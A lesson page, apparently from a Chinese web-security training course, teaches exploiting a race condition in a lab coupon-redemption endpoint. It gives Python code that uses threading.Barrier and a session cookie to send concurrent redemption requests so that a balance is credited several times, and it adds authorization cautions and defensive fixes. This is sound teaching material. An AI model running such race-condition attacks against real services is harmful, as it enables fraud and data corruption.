---
slug: race-coupon
order: 5
title: 并发竞态：让请求同时到达
minutes: 10
script: scripts/python/05_race_coupon.py
labs: race-coupon
tags: 并发, 竞态, threading
summary: 使用 threading.Barrier 对齐线程，在同一时刻兑换优惠券，观察检查—等待—写入窗口导致的多重入账。
---

## 学习目标

- 理解竞态条件的时间窗口，而不是只会“多开线程”；
- 使用 `threading.Barrier` 让并发请求尽量同时发出；
- 知道 `requests.Session` 不是线程安全的，并为每个线程创建独立连接。

## 运行

```bash
python scripts/python/05_race_coupon.py --workers 12
```

脚本登录 `lin.xiao`，重置钱包后用 12 个线程同时兑换 `WELCOME100`，最后查询钱包余额。如果竞态成功，余额会超过 100 并返回 flag。

## 关键代码

```python
barrier = threading.Barrier(args.workers)

def redeem(index):
    worker = requests.Session()
    worker.trust_env = False
    barrier.wait(timeout=10)
    return worker.post(
        f"{base}/api/race/redeem",
        headers={"Content-Type": "application/json", "Cookie": cookie_header},
        json={"coupon": "WELCOME100"},
        timeout=args.timeout,
    )
```

`barrier.wait()` 让线程在发请求前对齐；真正发起请求后，服务端的 `await sleep(80)` 让“已检查未使用”和“写入已使用”之间出现窗口。

## 工程化提醒

- 对真实目标不要使用过大的并发；先确认授权范围与速率限制；
- 线程数不是越多越好，先观察 2、6、12 的不同结果；
- 并发测试可能造成脏数据，需要先确认回滚/重置方式；
- 防御方应使用数据库唯一约束、原子更新或事务，而不是应用层“先查后写”。

## 对应关卡

- [race-coupon](#/labs/race-coupon)

## 练习

1. 分别用 2、6、12 个线程运行，记录成功次数；
2. 把请求结果写入 JSON 文件，作为测试证据；
3. 思考如果服务端把 `sleep` 去掉，脚本还能成功吗？为什么？
